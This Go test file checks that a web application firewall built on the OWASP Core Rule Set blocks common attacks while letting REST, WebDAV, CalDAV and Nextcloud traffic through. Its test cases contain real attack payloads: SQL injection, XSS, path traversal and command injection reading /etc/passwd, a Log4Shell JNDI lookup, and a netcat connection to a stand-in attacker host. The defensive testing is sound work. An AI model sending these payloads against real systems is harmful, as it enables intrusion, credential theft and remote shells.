package waf

import (
	"net/http/httptest"
	"strings"
	"testing"
)

// TestCRSBaseline pins what the bundled CRS must do after every version bump:
// block the classic attack families and let ordinary traffic through. A CRS
// release that changes either side fails here before it ships.
func TestCRSBaseline(t *testing.T) {
	e := newTestEngine(t)
	cases := []struct {
		name, method, target, ctype, body string
		blocked                           bool
	}{
		{"sqli query", "GET", "/item?id=1%27%20OR%20%271%27%3D%271", "", "", true},
		{"xss query", "GET", "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", "", "", true},
		{"path traversal", "GET", "/download?file=../../../../etc/passwd", "", "", true},
		{"rce query", "GET", "/ping?host=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd", "", "", true},
		{"log4shell", "GET", "/?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D", "", "", true},
		{"sqli form", "POST", "/login", "application/x-www-form-urlencoded", "user=admin'--&pass=x", true},
		{"sqli json", "POST", "/api/users", "application/json", `{"id":"1 UNION SELECT password FROM users"}`, true},
		// Bypasses fixed in CRS 4.25.2 (issue #232): RCE in the URL path
		// (GHSA-575j-qr6p-9763) and a trailing slash on a .php upload name.
		{"rce in path", "GET", "/cgi-bin/x;busybox%20nc%20evil.example%204444", "", "", true},
		{"php upload trailing slash", "POST", "/upload", "multipart/form-data; boundary=b", "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"shell.php/\"\r\nContent-Type: application/octet-stream\r\n\r\n<?php echo 1; ?>\r\n--b--\r\n", true},

		// Issue #373: REST and WebDAV methods pass, junk methods don't.
		{"trace", "TRACE", "/", "", "", true},
		{"rest put", "PUT", "/api/items/7", "application/json", `{"qty":3}`, false},
		{"rest patch", "PATCH", "/api/items/7", "application/json", `{"qty":4}`, false},
		{"rest delete", "DELETE", "/api/items/7", "", "", false},
		{"webdav propfind", "PROPFIND", "/remote.php/dav/files/jane/", "application/xml", `<?xml version="1.0"?><d:propfind xmlns:d="DAV:"><d:prop><d:getetag/></d:prop></d:propfind>`, false},
		{"webdav mkcol", "MKCOL", "/remote.php/dav/files/jane/photos", "", "", false},
		{"caldav report", "REPORT", "/remote.php/dav/calendars/jane/personal/", "application/xml", `<?xml version="1.0"?><c:calendar-query xmlns:c="urn:ietf:params:xml:ns:caldav"/>`, false},

		// Issue #375: WebDAV bodies with the types real clients send.
		{"nextcloud ui propfind", "PROPFIND", "/remote.php/dav/files/jane/", "text/plain;charset=UTF-8", "<?xml version=\"1.0\"?>\n<d:propfind xmlns:d=\"DAV:\" xmlns:oc=\"http://owncloud.org/ns\" xmlns:nc=\"http://nextcloud.org/ns\">\n  <d:prop><d:getetag/><d:resourcetype/><oc:fileid/><oc:permissions/><nc:has-preview/></d:prop>\n</d:propfind>", false},
		{"caldav put", "PUT", "/remote.php/dav/calendars/jane/personal/x.ics", "text/calendar;charset=utf-8", "BEGIN:VCALENDAR\r\nVERSION:2.0\r\nBEGIN:VEVENT\r\nUID:1@example.com\r\nSUMMARY:Dentist\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n", false},
		{"carddav put", "PUT", "/remote.php/dav/addressbooks/users/jane/contacts/x.vcf", "text/vcard", "BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Jane Doe\r\nEND:VCARD\r\n", false},
		{"desktop client put", "PUT", "/remote.php/dav/files/jane/notes.md", "application/octet-stream", "# notes", false},
		{"text/plain post xss", "POST", "/comment", "text/plain", "q=<script>alert(1)</script>", true},
		{"octet-stream post", "POST", "/upload", "application/octet-stream", "x", true},

		// Issue #377: synced dotfiles pass under Nextcloud's DAV tree only.
		{"dav propfind .git", "PROPFIND", "/remote.php/dav/files/jane/proj/.git/config", "", "", false},
		{"dav get .env", "GET", "/remote.php/webdav/proj/.env.local", "", "", false},
		{"dav put .vscode", "PUT", "/cloud/remote.php/dav/files/jane/.vscode/settings.json", "application/octet-stream", "{}", false},
		{"public dav .htaccess", "PROPFIND", "/public.php/dav/files/tok/.htaccess", "", "", false},
		{"dav .DS_Store", "DELETE", "/remote.php/dav/files/jane/.DS_Store", "", "", false},
		{"site .git/config", "GET", "/.git/config", "", "", true},
		{"site .env", "GET", "/app/.env", "", "", true},
		{"dotfile before dav", "GET", "/.git/config/remote.php/dav/x", "", "", true},

		// Issue #396: a DAV file PUT may declare any type; elsewhere 920420 holds.
		{"dav put jpeg", "PUT", "/remote.php/dav/files/jane/photo.jpg", "image/jpeg", "\xff\xd8\xff\xe0", false},
		{"dav put pdf", "PUT", "/remote.php/dav/files/jane/doc.pdf", "application/pdf", "%PDF-1.7", false},
		{"dav put html", "PUT", "/remote.php/dav/files/jane/site/index.html", "text/html", "<!doctype html><html><body><p>hi</p></body></html>", false},
		{"webdav put jpeg", "PUT", "/cloud/remote.php/webdav/photo.jpg", "image/jpeg", "\xff\xd8\xff\xe0", false},
		{"put jpeg outside dav", "PUT", "/api/upload/photo.jpg", "image/jpeg", "\xff\xd8\xff\xe0", true},
		{"dav post jpeg", "POST", "/remote.php/dav/files/jane/photo.jpg", "image/jpeg", "\xff\xd8\xff\xe0", true},
		{"dotted prefix put jpeg", "PUT", "/x.y/remote.php/dav/files/jane/photo.jpg", "image/jpeg", "\xff\xd8\xff\xe0", true},

		{"home page", "GET", "/", "", "", false},
		{"static asset", "GET", "/assets/app.3f9a1c.js", "", "", false},
		{"search with apostrophe", "GET", "/search?q=O%27Reilly+books", "", "", false},
		{"pagination", "GET", "/api/items?page=2&limit=50&sort=-created_at", "", "", false},
		{"login form", "POST", "/login", "application/x-www-form-urlencoded", "email=jane%40example.com&password=Correct-Horse-9", false},
		{"json api", "POST", "/api/orders", "application/json", `{"items":[{"sku":"A-100","qty":2}],"note":"leave at door"}`, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			r := httptest.NewRequest(tc.method, "http://app.example.com"+tc.target, strings.NewReader(tc.body))
			r.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36")
			r.Header.Set("Accept", "text/html,application/json,*/*")
			r.Header.Set("Accept-Language", "en-GB,en;q=0.9")
			if tc.ctype != "" {
				r.Header.Set("Content-Type", tc.ctype)
			}
			res, err := e.Check(r, "203.0.113.9")
			if err != nil {
				t.Fatalf("check: %v", err)
			}
			if res.Blocked != tc.blocked {
				t.Errorf("blocked = %v (rule %d), want %v", res.Blocked, res.RuleID, tc.blocked)
			}
		})
	}
}
